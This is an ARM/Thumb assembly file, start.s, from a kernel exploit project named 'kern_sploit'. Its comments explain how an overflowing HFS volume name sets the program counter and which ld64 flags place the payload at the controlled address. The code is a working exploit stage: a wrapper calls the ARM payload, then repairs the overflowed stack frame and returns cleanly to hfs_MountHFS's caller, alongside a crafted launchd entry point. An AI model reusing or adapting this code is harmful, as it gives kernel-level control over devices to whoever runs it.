/* start.s — HFS-overflow entry layout for kern_sploit (layout law derived
 * from ld64-957.1 experiments)
 *
 * The overflow sets PC=0x00010001 (Thumb; the last two volume-name chars
 * give PC = char87 | char88<<16, so the entry must be an odd address in
 * 0x10000..0x100FF). The measured linker behavior (ld64-957.1) is:
 *   -segaddr __TEXT X:   TEXT vm = align_up(X, 0x4000), header at file vm-X
 *   __text = TEXT vm + 0x4000 with -seg_page_size __TEXT 0x4000
 *            -sectalign __TEXT __text 0x4000
 * With -segaddr __TEXT 0xc000 the segment is 0xc000..0x14000 and __text
 * starts at exactly 0x10000 (0xc000 + one 0x4000 header page), so _payload
 * sits at 0x10002 with NO in-section padding. This is the recipe that also
 * yields clean, NON-OVERLAPPING segment file ranges (an -image_base 0x8000
 * + -seg_page_size 0x1000 build instead produces __TEXT file ranges that
 * overlap __DATA/__LINKEDIT, a malformed Mach-O that makes the crafted
 * launchd's exec fail and panics the device).
 *
 * The prefix bytes execute harmlessly and control falls into the wrapper,
 * which calls the ARM body _real_payload (payload.S) and then performs the
 * return sequence: r0=0x1000, skip 0xe4 bytes of the overflow frame,
 * restore r8/r10/r11 and r4-r7, and return to hfs_MountHFS's caller with
 * SP = S+0x104.
 *
 * The wrapper is Thumb; the body is ARM in payload.S, hence blx.
 * The picker links its own startup (picker/start.s) without this wrapper.
 */

    .syntax unified
    .section __TEXT,__text,regular,pure_instructions
    .p2align 2
    .short 0xa0e1                  /* bytes e1 a0 at 0x10000 */

    .thumb
    .globl _payload
    .thumb_func _payload
_payload:                          /* 0x10002 */
    blx  _real_payload             /* ARM body; 4-byte Thumb BLX */
    movs r0, #16
    lsls r0, r0, #8                /* r0 = 0x1000 */
    add sp, #228                   /* S+0xe4 */
    pop {r2, r3, r4}
    mov r8, r2
    mov r10, r3
    mov r11, r4
    pop {r4, r5, r6, r7, pc}       /* back to hfs_MountHFS's caller */

    .short 0xa0e1                  /* filler at 0x10016 (never executed) */
    .arm
    .p2align 2
    .globl start
start:                             /* 0x10018 — normal process entry */
    ldr r0, [sp]
    add r1, sp, #4
    add r2, r1, r0, lsl #2
    add r2, r2, #4
    bic sp, sp, #7
    bl _main
    bl _exit
1:  b 1b
